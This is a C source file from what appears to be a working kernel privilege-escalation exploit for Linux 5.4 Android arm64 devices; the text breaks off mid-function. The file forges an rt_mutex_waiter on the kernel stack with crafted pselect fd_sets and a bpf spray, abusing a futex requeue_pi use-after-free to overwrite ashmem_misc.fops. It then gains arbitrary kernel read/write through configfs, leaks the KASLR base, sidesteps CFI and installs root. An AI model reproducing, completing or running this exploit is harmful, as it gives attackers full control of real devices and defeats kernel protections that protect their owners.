#include "common.h"

#ifndef PSELECT_CFI_ROUTE_ATTEMPTS
#define PSELECT_CFI_ROUTE_ATTEMPTS 24
#endif
#ifndef PSELECT_CFI_REPREPARE_EVERY
#define PSELECT_CFI_REPREPARE_EVERY 1
#endif

atomic_int cfi_stage_done;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
int kaslr_step;
uint64_t kaslr_fops_alias;
uint64_t kaslr_open_ptr;
uint64_t kaslr_ioctl_ptr;
uint64_t kaslr_mmap_ptr;
uint64_t kaslr_release_ptr;
uint64_t kaslr_show_fdinfo_ptr;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t kaslr_expected_ioctl;
uint64_t kaslr_expected_mmap;
uint64_t kaslr_expected_release;
uint64_t kaslr_expected_show_fdinfo;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;

static int route_delay_usec(int attempt) {
  static const int delays[] = {
    50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
  };

  int count = (int)(sizeof(delays) / sizeof(delays[0]));
  return delays[(attempt - 1) % count];
}

void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}

uint64_t fdset_get_word(const fd_set *set, int word) {
  const unsigned long *bits = (const unsigned long *)set;
  return bits[word];
}

static int pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (PSELECT_ROUTE_NFDS + bits_per_word - 1) / bits_per_word;
}

static int pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value) {
  if (global_word < 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      return 1;
    case 1:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 2:
      fdset_put_word(ex, word_idx, value);
      return 1;
    default:
      return 0;
  }
}

static void pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name) {
  int global_word = PSELECT_WAITER_WORD_SHIFT + waiter_word;
  int placed = pselect_put_global_word(
      in, out, ex, words_per_set, global_word, value);
  if (!placed) {
    pr_warning("pselect cannot place %s waiter_word=%d global_word=%d "
               "words_per_set=%d nfds=%d\n",
               name, waiter_word, global_word, words_per_set,
               PSELECT_ROUTE_NFDS);
  }
}

static int pselect_simple_layout(void) {
  const char *env = getenv("PSELECT_SIMPLE_LAYOUT");
  if (env && env[0]) {
    return strcmp(env, "0") != 0 && strcasecmp(env, "false") != 0 &&
           strcasecmp(env, "no") != 0;
  }

  /*
   * rodin's proven route used the legacy compact fdset shape.  Targets with
   * non-zero generated stack overlap need the shifted waiter-word layout.
   */
  return PSELECT_WAITER_WORD_SHIFT == 0;
}

void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd) {
  int selected_fd = -1;

  if (pselect_simple_layout()) {
    selected_fd = fcntl(write_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
    if (selected_fd < 0) {
      pr_warning("pselect F_DUPFD write errno=%d\n", errno);
      return;
    }
  } else {
    selected_fd = fcntl(read_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
    if (selected_fd < 0) {
      pr_warning("pselect F_DUPFD read errno=%d\n", errno);
      return;
    }
  }

  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(selected_fd, fd);
    }
  }
  close(selected_fd);
  dup2(read_fd, PSELECT_ROUTE_NFDS - 1);
  FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
}

void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  if (pselect_simple_layout()) {
    fdset_put_word(in, 0, fake_w0);
    fdset_put_word(in, 1, 0);
    fdset_put_word(in, 2, 0);
    fdset_put_word(in, 3, 0);
    fdset_put_word(ex, 0, text_addr(INIT_TASK));
    fdset_put_word(ex, 1, fake_lock);
    fdset_put_word(ex, 2, 3);
    fdset_put_word(ex, 3, 0);
    pr_info("pselect fdset simple layout shift=%d\n",
            PSELECT_WAITER_WORD_SHIFT);
    return;
  }

  int words_per_set = pselect_words_per_set();
  struct pselect_waiter_word {
    int word;
    uint64_t value;
    const char *name;
  } words[] = {
    {2, fake_fops, "tree_pc"},
    {3, 0, "tree_right"},
    {4, data_addr(ASHMEM_MISC_FOPS), "tree_left"},
    {5, fake_fops, "pi_parent"},
    {6, 0, "pi_right"},
    {7, data_addr(ASHMEM_MISC_FOPS), "pi_left"},
    {8, text_addr(INIT_TASK), "task"},
    {9, fake_lock, "lock"},
    {10, ((uint64_t)FAKE_WAITER_PRIO << 32) | 3, "wake_prio"},
    {11, 0, "deadline"},
    {12, 0, "ww_ctx"},
  };
  for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
    struct pselect_waiter_word *w = &words[i];
    pselect_put_waiter_word(
        in, out, ex, words_per_set, w->word, w->value, w->name);
  }
  pr_info("pselect fdset shifted layout shift=%d words_per_set=%d\n",
          PSELECT_WAITER_WORD_SHIFT, words_per_set);
}

/* Linux 5.4 stack layout: futex_wait_requeue_pi leaves rt_mutex_waiter at
 * SP0-0x180; pselect's user-controlled stack_fds only reaches SP0-0x1A8.
 * __arm64_sys_bpf copies union bpf_attr (0x70 bytes) to SP0-0x168, which
 * overlaps rt_mutex_waiter+0x18 .. +0x88 (pi_tree_entry, task, lock,
 * prio, deadline). Passing an invalid cmd makes the syscall fail cleanly
 * right after the copy, with no kernel allocations. */
void bpf_fake_waiter_spray_once(void) {
  const char *shift_env = getenv("BPF_SPRAY_SHIFT");
  size_t shift;
  if (shift_env && shift_env[0]) {
    shift = (size_t)(strtoul(shift_env, NULL, 0) & 0x70);
  } else {
    /* SP0-0x150 waiter base, bpf buffer SP0-0x168 -> pi_tree_entry at +0x30 */
    shift = 0x30;
  }
  if (shift > 0x48) {
    shift = 0;
  }

  unsigned char attr[0x70];
  memset(attr, 0, sizeof(attr));
  uint64_t write_pc = fake_fops;
  uint64_t write_right = data_addr(ASHMEM_MISC_FOPS);
  uint64_t write_left = 0;
  /* Point waiter->task at our controlled payload task, never INIT_TASK:
   * touching the static init_task (refcount/pi_list) leaves a kernel landmine. */
  uint64_t waiter_task = fake_task;
  uint64_t fake_lock_word = fake_lock;
  if (PSELECT_WAITER_WORD_SHIFT != 0) {
    /* shifted payload uses the pi-tree endpoint as the write target */
    write_pc = fake_fops;
    write_right = data_addr(ASHMEM_MISC_FOPS);
  }
  /* IDA (sub_1C3800, 0x1c3b1c): when W25==1, rt_mutex_adjust_prio_chain
   * calls rb_erase(task->pi_blocked_on->tree_entry, next_lock->waiters).
   * For the 5.4 waiter at SP0-0x150, tree_entry (+0x00) is at attr+0x18
   * with BPF_SPRAY_SHIFT=0x30. rb_erase's leaf branch writes
   * *(node->rb_right) = node->__rb_parent_color, i.e. fake_fops into
   * ashmem_misc.fops. Leave pi_tree_entry forged below for later iterations. */
  if (shift >= 0x18) {
    put64(attr, shift - 0x18, fake_fops);
    put64(attr, shift - 0x10, 0);
    put64(attr, shift - 0x08, data_addr(ASHMEM_MISC_FOPS));
  }
  if (getenv("BOOTID_PROBE")) {
    if (shift >= 0x18) {
      put64(attr, shift - 0x18, 2);
      put64(attr, shift - 0x10, 0);
      put64(attr, shift - 0x08, SLIDE_RANDOM_BOOT_ID_DATA);
    }
  }
  put64(attr, shift + 0x00, write_pc);
  put64(attr, shift + 0x08, write_right);
  put64(attr, shift + 0x10, write_left);
  put64(attr, shift + 0x18, waiter_task);
  put64(attr, shift + 0x20, fake_lock_word);
  put32(attr, shift + 0x28, FAKE_WAITER_PRIO);
  put64(attr, shift + 0x30, 0);
  syscall(SYS_bpf, 0, attr, sizeof(attr));
}

void do_pselect_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("pselect route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  int calls = 0;
  int success = 0;
  int route_verified = 0;
  for (int route_attempt = 1; route_attempt <= PSELECT_CFI_ROUTE_ATTEMPTS;
       route_attempt++) {
    if (route_attempt != 1 && PSELECT_CFI_REPREPARE_EVERY > 0 &&
        ((route_attempt - 1) % PSELECT_CFI_REPREPARE_EVERY) == 0) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
      if (!page_base || !fake_lock || !fake_fops) {
        cfi_last_step = 34;
        cfi_last_errno = errno;
        pr_error("pselect retry page prepare failed attempt=%d base=%016zx "
                 "lock=%016zx fops=%016zx\n",
                 route_attempt, page_base, fake_lock, fake_fops);
        break;
      }
    }

    int pipefd[2];
    SYSCHK(pipe(pipefd));
    int high_read = fcntl(pipefd[0], F_DUPFD, PSELECT_ROUTE_NFDS + 16);
    if (high_read < 0) {
      cfi_last_step = 31;
      cfi_last_errno = errno;
      pr_error("pselect F_DUPFD read errno=%d\n", errno);
      close(pipefd[0]);
      close(pipefd[1]);
      break;
    }

    fd_set in;
    fd_set out;
    fd_set ex;
    prepare_pselect_fdsets(&in, &out, &ex);
    open_selected_fds(&in, &out, &ex, high_read, pipefd[1]);

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&punch_consume_stop, 0);
    int delay_usec = route_delay_usec(route_attempt);
    atomic_store(&main_route_delay_usec, delay_usec);
    atomic_store(&punch_consume_go, route_attempt);

    struct timespec timeout = {
      .tv_sec = PSELECT_TIMEOUT_SEC,
      .tv_nsec = 0,
    };
    struct timespec *timeoutp = &timeout;

    /* Keep the waiter thread inside __arm64_sys_bpf while the consumer
     * triggers sched_setattr_tid(), so its kernel stack holds the forged
     * rt_mutex_waiter at the UAF address (SP0 - 0x180). */
    errno = 0;
    for (int spray = 0; spray < 400000 && atomic_load(&punch_consume_go); spray++) {
      bpf_fake_waiter_spray_once();
    }
    int ret = 0;
    int saved_errno = errno;
    atomic_store(&punch_consume_go, 0);
    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("pselect returned attempt=%d ret=%d errno=%d calls=%d success=%d delay=%d\n",
            route_attempt, ret, saved_errno, calls, success, delay_usec);

    int route_signal = calls > 0 && success > 0;
    if (route_signal) {
      if (try_cfi_stage()) {
        cfi_last_step = 0;
        route_verified = 1;
      } else if (!cfi_last_step) {
        cfi_last_step = 32;
      }
    } else if (!route_verified) {
      cfi_last_step = 33;
      cfi_last_errno = saved_errno;
    }

    close(high_read);
    close(pipefd[0]);
    close(pipefd[1]);

    if (route_verified || cfi_dirty_seen || !route_signal) {
      break;
    }
    pr_info("pselect cfi miss attempt=%d/%d step=%d errno=%d; refreshing FOPS page\n",
            route_attempt, PSELECT_CFI_ROUTE_ATTEMPTS, cfi_last_step,
            cfi_last_errno);
  }
  pr_info("pselect route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);
}

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(CFI_NOOP_LLSEEK);
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  return wr == (ssize_t)sizeof(llseek) &&
         rd == (ssize_t)sizeof(after) &&
         after == llseek;
}

int refresh_fake_fops_text(int fd) {
  struct fops_slot {
    size_t off;
    uint64_t value;
  } slots[] = {
    /* 5.4 configfs uses the old (file, buf, count, ppos) ABI; all values are
     * CFI canonical jump-table slots (raw function addresses fail CFI). */
    {FOPS_READ_OFF, text_addr(CFI_CONFIGFS_READ_FILE)},
    {FOPS_WRITE_OFF, text_addr(CFI_CONFIGFS_WRITE_BIN_FILE)},
    {FOPS_IOCTL_OFF, text_addr(CFI_ASHMEM_IOCTL)},
    {FOPS_COMPAT_IOCTL_OFF, text_addr(CFI_COMPAT_ASHMEM_IOCTL)},
    {FOPS_MMAP_OFF, text_addr(CFI_ASHMEM_MMAP)},
    {FOPS_OPEN_OFF, text_addr(CFI_ASHMEM_OPEN)},
    {FOPS_RELEASE_OFF, text_addr(CFI_ASHMEM_RELEASE)},
    /* Keep splice_read disabled: copy_splice_read dereferences read_iter
     * (0 in fake_fops) with a CFI check and no NULL guard -> panic. */
    {FOPS_SPLICE_READ_OFF, 0},
    {FOPS_SHOW_FDINFO_OFF, text_addr(CFI_ASHMEM_SHOW_FDINFO)},
  };

  for (size_t i = 0; i < sizeof(slots) / sizeof(slots[0]); i++) {
    uintptr_t target = fake_fops + slots[i].off;
    if (kernel_write_data(fd, target, &slots[i].value,
        sizeof(slots[i].value)) !=
        (ssize_t)sizeof(slots[i].value)) {
      return 0;
    }
  }
  return 1;
}

/* Once the exploit no longer needs configfs read/write through its own fd,
 * zero the dangerous drop-in slots. Write last: the final write uses the
 * fake write slot to zero itself. */
static int lock_down_fake_fops(int fd) {
  uint64_t zero = 0;
  if (configfs_write_once(fd, fake_fops + FOPS_READ_OFF,
                          &zero, sizeof(zero)) != (ssize_t)sizeof(zero)) {
    return 0;
  }
  if (configfs_write_once(fd, fake_fops + FOPS_SPLICE_READ_OFF,
                          &zero, sizeof(zero)) != (ssize_t)sizeof(zero)) {
    return 0;
  }
  if (configfs_write_once(fd, fake_fops + FOPS_WRITE_OFF,
                          &zero, sizeof(zero)) != (ssize_t)sizeof(zero)) {
    return 0;
  }
  return 1;
}

int leak_kernel_base(int fd) {
  kaslr_fops_alias = p0_data_alias(ASHMEM_FOPS);
  kaslr_open_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_OPEN_OFF);
  kaslr_ioctl_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_IOCTL_OFF);
  kaslr_mmap_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_MMAP_OFF);
  kaslr_release_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_RELEASE_OFF);
  kaslr_show_fdinfo_ptr =
    kernel_read64(fd, kaslr_fops_alias + FOPS_SHOW_FDINFO_OFF);

  if (!is_kernel_ptr(kaslr_open_ptr) || !is_kernel_ptr(kaslr_ioctl_ptr) ||
      !is_kernel_ptr(kaslr_mmap_ptr) || !is_kernel_ptr(kaslr_release_ptr) ||
      !is_kernel_ptr(kaslr_show_fdinfo_ptr)) {
    kaslr_step = 1;
    return 0;
  }

  kaslr_base = kaslr_open_ptr - CFI_ASHMEM_OPEN_OFF;
  kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
  kaslr_done = 1;
  kaslr_expected_ioctl = text_addr(CFI_ASHMEM_IOCTL);
  kaslr_expected_mmap = text_addr(CFI_ASHMEM_MMAP);
  kaslr_expected_release = text_addr(CFI_ASHMEM_RELEASE);
  kaslr_expected_show_fdinfo = text_addr(CFI_ASHMEM_SHOW_FDINFO);

  if (kaslr_ioctl_ptr != kaslr_expected_ioctl ||
      kaslr_mmap_ptr != kaslr_expected_mmap ||
      kaslr_release_ptr != kaslr_expected_release ||
      kaslr_show_fdinfo_ptr != kaslr_expected_show_fdinfo) {
    kaslr_done = 0;
    kaslr_step = 2;
    return 0;
  }

  if (!refresh_fake_fops_text(fd)) {
    kaslr_done = 0;
    kaslr_step = 3;
    return 0;
  }

  kaslr_step = 0;
  return 1;
}

int restore_slide_boot_id(int fd) {
  uintptr_t boot_id_data = SLIDE_RANDOM_BOOT_ID_DATA;
  slide_bootid_want = slide_canon_addr(SLIDE_SYSCTL_BOOTID);
  configfs_read_once(
      fd, boot_id_data, &slide_bootid_before, sizeof(slide_bootid_before));
  slide_bootid_restore_ret =
    configfs_write_once(
        fd, boot_id_data, &slide_bootid_want, sizeof(slide_bootid_want));
  configfs_read_once(
      fd, boot_id_data, &slide_bootid_after, sizeof(slide_bootid_after));
  pr_info("slide restore boot_id data pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), slide_bootid_restore_ret,
          (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want,
          (unsigned long long)slide_bootid_after, errno);
  return slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
         slide_bootid_after == slide_bootid_want;
}

int install_child_root(int fd) {
  return install_pipe_physrw(fd) && install_android_root(fd);
}

int try_cfi_stage(void) {
  cfi_attempts++;
  int fd = open_ashmem_device();
  int dirty = 0;
  int early_restored = 0;
  uint64_t original_fops = 0;

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    return 0;
  }
  if (getenv("CFG_DEBUG")) {
    pr_info("cfi_stage fd=%d attempt=%d\n", fd, cfi_attempts);
  }

  uintptr_t misc_fops = data_addr(ASHMEM_MISC_FOPS);
  uint64_t pre_fops = 0;
  ssize_t pre_rb = configfs_read_once(
      fd, misc_fops, &pre_fops, sizeof(pre_fops));
  if (pre_rb != (ssize_t)sizeof(pre_fops) || pre_fops != fake_fops) {
    fops_before = pre_fops;
    cfi_last_step = 4;
    cfi_last_errno = errno;
    pr_info("cfi pre_fops miss rb=%zd misc=%016zx got=%016llx want=%016zx errno=%d\n",
            pre_rb, misc_fops, (unsigned long long)pre_fops, fake_fops, errno);
    if (getenv("FOPS_PROBE")) {
      errno = 0;
      ssize_t pw = pwrite(fd, "V", 1, 0);
      pr_info("fops-probe pwrite=%zd errno=%d\n", pw, errno);
    }
    goto fail;
  }
  fops_before = pre_fops;

  /* Window confirmed: our fd already holds fake_fops in file->f_op, so the
   * global ashmem_misc.fops can be restored right now. configfs read/write
   * keep working through this fd; every other /dev/ashmem open gets the real
   * ashmem_fops from now on. Cuts the hijack window from the whole stage to
   * open + pre_fops read. Requires the KASLR slide; if it is not known yet,
   * the restore is done right after leak_kernel_base() below. */
  if (kaslr_done) {
    original_fops = canon_addr(ASHMEM_FOPS);
    ssize_t restore = configfs_write_once(
        fd, misc_fops, &original_fops, sizeof(original_fops));
    cfi_restore_ret = restore;
    pr_info("cfi early restore misc_fops ret=%zd want=%016zx errno=%d\n",
            restore, original_fops, errno);
    if (restore != (ssize_t)sizeof(original_fops)) {
      cfi_last_step = 5;
      cfi_last_errno = errno;
      goto fail;
    }

    uint64_t after = 0;
    ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
    fops_after = after;
    pr_info("cfi early restore verify rb=%zd misc=%016zx want=%016zx\n",
            ra, (size_t)after, (size_t)original_fops);
    if (ra != (ssize_t)sizeof(after) || after != original_fops) {
      cfi_last_step = 6;
      cfi_last_errno = errno;
      goto fail;
    }
    early_restored = 1;
  }

  /* Repair llseek as soon as possible so no orphan can hit the rb_erase
   * alias left in the fake table. */
  if (!repair_fake_fops_llseek(fd)) {
    cfi_last_step = 2;
    cfi_last_errno = errno;
    goto fail;
  }
  cfi_read_slot_ret = sizeof(uint64_t);

  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  ssize_t n =
    configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  cfi_write_ret = n;
  pr_info("cfi write ret=%zd errno=%d\n", n, errno);
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = errno;
    goto fail;
  }
  dirty = 1;
  cfi_dirty_seen = 1;

  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r =
    configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  cfi_read_ret = r;
  pr_info("cfi read ret=%zd errno=%d\n", r, errno);
  if (r != (ssize_t)sizeof(readback) ||
      memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    goto fail;
  }

  if (early_restored) {
    uint64_t before = 0;
    ssize_t rb = configfs_read_once(fd, misc_fops, &before, sizeof(before));
    if (rb != (ssize_t)sizeof(before) || before != original_fops) {
      cfi_last_step = 4;
      cfi_last_errno = errno;
      goto fail;
    }
  }

  if (!restore_slide_boot_id(fd)) {
    cfi_last_step = 10;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!leak_kernel_base(fd)) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!early_restored) {
    original_fops = canon_addr(ASHMEM_FOPS);
    ssize_t restore = configfs_write_once(
        fd, misc_fops, &original_fops, sizeof(original_fops));
    cfi_restore_ret = restore;
    pr_info("cfi restore misc_fops ret=%zd want=%016zx errno=%d\n",
            restore, original_fops, errno);
    if (restore != (ssize_t)sizeof(original_fops)) {
      cfi_last_step = 5;
      cfi_last_errno = errno;
      goto fail;
    }
    uint64_t after = 0;
    ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
    fops_after = after;
    if (ra != (ssize_t)sizeof(after) || after != original_fops) {
      cfi_last_step = 6;
      cfi_last_errno = errno;
      goto fail;
    }
    early_restored = 1;
  }

  int installed = 0;
  pipe_stage_attempts = 0;
  for (int attempt = 0; attempt < PIPE_MAX_ATTEMPTS; attempt++) {
    pipe_stage_attempts++;
    if (attempt != 0) {
      reset_pipe_attempt();
    }
    if (install_child_root(fd)) {
      installed = 1;
      break;
    }
    if (pipe_cache_gate_ok && physrw_read_ok && physrw_write_ok &&
        physrw_read64_ok && physrw_write64_ok) {
      break;
    }
  }

  if (!installed) {
    cfi_last_step = 8;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t null_owner = 0;
  ssize_t owner =
    configfs_write_once(fd, fake_fops, &null_owner, sizeof(null_owner));
  cfi_owner_ret = owner;
  if (!lock_down_fake_fops(fd)) {
    pr_warning("cfi fake_fops lock_down failed\n");
  }
  SYSCHK(close(fd));
  if (owner == (ssize_t)sizeof(null_owner) &&
      cfi_restore_ret == (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 0;
    cfi_last_errno = 0;
    atomic_store(&cfi_stage_done, 1);
    return 1;
  }
  cfi_last_step = 7;
  cfi_last_errno = errno;
  return 0;

fail:
  if (dirty) {
    /* misc.fops was already restored right after the pre_fops check. */
    uint64_t null_owner_fail = 0;
    cfi_owner_ret = configfs_write_once(
        fd, fake_fops, &null_owner_fail, sizeof(null_owner_fail));
    repair_fake_fops_llseek(fd);
    if (!lock_down_fake_fops(fd)) {
      pr_warning("cfi fake_fops lock_down failed in fail path\n");
    }
  }
  SYSCHK(close(fd));
  return 0;
}

/* Linux 5.4.276 stack geometry (IDA):
 *   __arm64_sys_pselect6 0x4a4438 (frame 0x10) -> __do_sys_pselect6 0x4a4468
 *   (frame 0x90) -> core_sys_select 0x4a30e8 (frame 0x1c0).
 *   stack_fds (bits) = SP0 - 0x210; nfds=320 -> size=FDS_BYTES(320)=0x28:
 *     fds.in     = SP0 - 0x210
 *     fds.out    = SP0 - 0x1E8
 *     fds.ex     = SP0 - 0x1C0  == dangling rt_mutex_waiter + 0x00 (0x28 B)
 *     fds.res_in = SP0 - 0x198  == dangling rt_mutex_waiter + 0x28 (0x28 B)
 * The dangling waiter comes from futex_wait_requeue_pi 0x246d40 (v98 at
 * xsp+0x90); the call chain __arm64_sys_futex 0x24b744 (0x90) -> do_futex
 * 0x2425a4 (0x20) -> futex_wait_requeue_pi (0x1a0) puts it at SP0-0x1C0.
 * (futex_wait_restart 0x24b6c0, frame 0x20, is NOT the syscall entry.)
 * res_in is the kernel's readable-fd bitmap: bit b of res_in is set iff
 * bit b of `in` is set and fd b is readable (regular file =>
 * DEFAULT_POLLMASK, no POLLPRI so `ex` bits never produce res_ex).
 * So `in` = desired res_in = waiter +0x28..+0x50:
 *   word0 (fds   0.. 63) pi_tree.rb_left  = 0
 *   word1 (fds  64..127) waiter->task     = &init_task
 *   word2 (fds 128..191) waiter->lock     = fake_lock
 *   word3 (fds 192..255) waiter->prio|pad = FAKE_WAITER_PRIO
 *   word4 (fds 256..319) waiter->deadline = 0
 * and `ex` = waiter +0x00..+0x28:
 *   word0 tree_entry.__rb_parent_color = fake_fops
 *   word1 tree_entry.rb_right          = 0
 *   word2 tree_entry.rb_left           = data_addr(ASHMEM_MISC_FOPS)
 * rb_erase(waiter->tree_entry, &fake_lock->waiters) then stores
 * rb_parent_color into rb_left:  *(ashmem_misc.fops) = fake_fops.
 * MUST return without issuing any further syscall: the forged waiter only
 * exists on this thread's kernel stack until the chain walk consumes it. */
int pselect54_forge_waiter(void) {
  const int nfds = 320;
  fd_set in;
  fd_set out;
  FD_ZERO(&in);
  FD_ZERO(&out);
  FD_ZERO(&pselect54_shared_ex);

  /* ex: waiter +0x00 .. +0x28 (shared global watched by pi_walker_thread) */
  uintptr_t leaf_target = data_addr(ASHMEM_MISC_FOPS);
  if (getenv("PSELECT54_CANARY")) {
    /* diagnostic: write fake_fops into sysctl_bootid[16] (image offset
     * 0x271ae89; the ctl_table.data pointer at 0x236e570 points here).
     * The first 8 uuid bytes change -> visible through
     * /proc/sys/kernel/random/boot_id. */
    leaf_target = SLIDE_SYSCTL_BOOTID;
  }
  fdset_put_word(&pselect54_shared_ex, 0, fake_fops);
  fdset_put_word(&pselect54_shared_ex, 1, 0);
  fdset_put_word(&pselect54_shared_ex, 2, leaf_target);
  fdset_put_word(&pselect54_shared_ex, 3, 0);
  fdset_put_word(&pselect54_shared_ex, 4, 0);

  /* in: bitmap -> res_in = waiter +0x28 .. +0x50 */
  uint64_t lock_word = (uint64_t)fake_lock;
  if (getenv("PI_LOCK_PROBE")) {
    /* diagnostic: point waiter->lock at ashmem_misc.fops (first word is
     * &ashmem_fops, non-zero) so raw_spin_trylock() fails and the chain
     * spins in its retry loop if (and only if) it was entered. */
    lock_word = (uint64_t)data_addr(ASHMEM_MISC_FOPS);
  }
  if (getenv("PI_LOCK_PROBE2")) {
    /* diagnostic: point waiter->lock at the zero region of our payload page
     * (payload_base+0x400).  If the payload page really is ours the trylock
     * succeeds and the chain reaches the rb_erase write. */
    lock_word = (uint64_t)(fake_fops + 0x400);
  }
  if (getenv("PI_LOCK_PROBE3")) {
    /* diagnostic (OBSOLETE, see docs/15): 0x22d6aa0 is mod_tree.addr_max, a
     * live variable (non-zero once modules are loaded) -> trylock fails and
     * the chain spins in its retry loop; not a zero hole. */
    lock_word = (uint64_t)data_addr(KIMAGE_TEXT_BASE + 0x22d6aa0ULL);
  }
  if (getenv("PI_LOCK_PROBE4")) {
    /* diagnostic: verified zero .bss padding (image 0x2483c00, 0x400 bytes
     * between __bss_start/_edata and empty_zero_page; zeroed by
     * __primary_switched, 0 xrefs, 0 literal pointers). With W25=1 the chain
     * reaches the rb_erase write (0x15e9eb8) regardless of the payload page;
     * combine with PSELECT54_CANARY + PSELECT54_TASK_INIT to observe it. */
    lock_word = (uint64_t)data_addr(KIMAGE_TEXT_BASE + 0x2483c00ULL);
  }
  uint64_t prio_word = (uint64_t)(uint32_t)FAKE_WAITER_PRIO;
  /* Always &init_task. In the happy path (our payload page) waiter->task is
   * never read: fake_lock->owner = fake_task|1 > 1 takes iteration 2, where
   * fake_task->pi_blocked_on == 0 returns cleanly. But if fake_lock lands on
   * a foreign/zero page with wait_lock == 0 and owner <= 1, the wake branch
   * calls try_to_wake_up(waiter->task). init_task.state == 0 (TASK_RUNNING)
   * makes that call exit early without touching rq/refcount, avoiding the
   * NULL+0x81c Oops seen in pselect54_hunt10_5. */
  uint64_t task_word = (uint64_t)text_addr(INIT_TASK);
  fdset_put_word(&in, 0, 0);
  fdset_put_word(&in, 1, task_word);
  fdset_put_word(&in, 2, lock_word);
  fdset_put_word(&in, 3, prio_word);
  fdset_put_word(&in, 4, 0);

  /* Keep the page-reclaim socketpair (holds the payload page) out of the
   * fd number range this function re-writes with dup2. */
  hoist_reclaim_fds();

  int ready = open("/dev/null", O_RDONLY | O_CLOEXEC);
  if (ready < 0) {
    pr_warning("pselect54 open /dev/null errno=%d\n", errno);
    return -errno;
  }
  /* core_sys_select clamps n to files->fdt->max_fds; force max_fds >= 320
   * so n stays 320 and size stays 0x28 (the geometry above). */
  if (dup2(ready, 400) < 0) {
    pr_warning("pselect54 dup2(400) errno=%d\n", errno);
  }

  /* do_select fails with -EBADF if any fd with a bit set in in|out|ex is
   * not an open file. Arm every bit position of in|ex with the readable
   * /dev/null fd (DEFAULT_POLLMASK: readable, never POLLPRI -> no res_ex). */
  uint64_t in_words[5] = {0, task_word, lock_word, prio_word, 0};
  uint64_t ex_words[5] = {fake_fops, 0, leaf_target, 0, 0};
  for (int w = 0; w < 5; w++) {
    uint64_t bits = in_words[w] | ex_words[w];
    for (int b = 0; b < 64; b++) {
      if ((bits >> b) & 1ULL) {
        dup2(ready, w * 64 + b);
      }
    }
  }

  pr_info("pselect54 forge fops=%016zx lock=%016zx prio=%u nfds=%d ready=%d\n",
          (size_t)fake_fops, (size_t)fake_lock, (unsigned)FAKE_WAITER_PRIO,
          nfds, ready);

  struct timespec ts;
  ts.tv_sec = 0;
  ts.tv_nsec = 0;
  errno = 0;
  /* The kernel copies res_ex=0 into pselect54_shared_ex (last of the three
   * set_fd_set copies, after res_in) and that zeroing is pi_walker_thread's
   * early trigger while this thread is still inside core_sys_select. */
  atomic_store(&pi_forge_armed, 1);
  /* Non-blocking poll: every armed fd is immediately readable, do_select
   * fills res_in from the readable-fd bitmap and returns at once. */
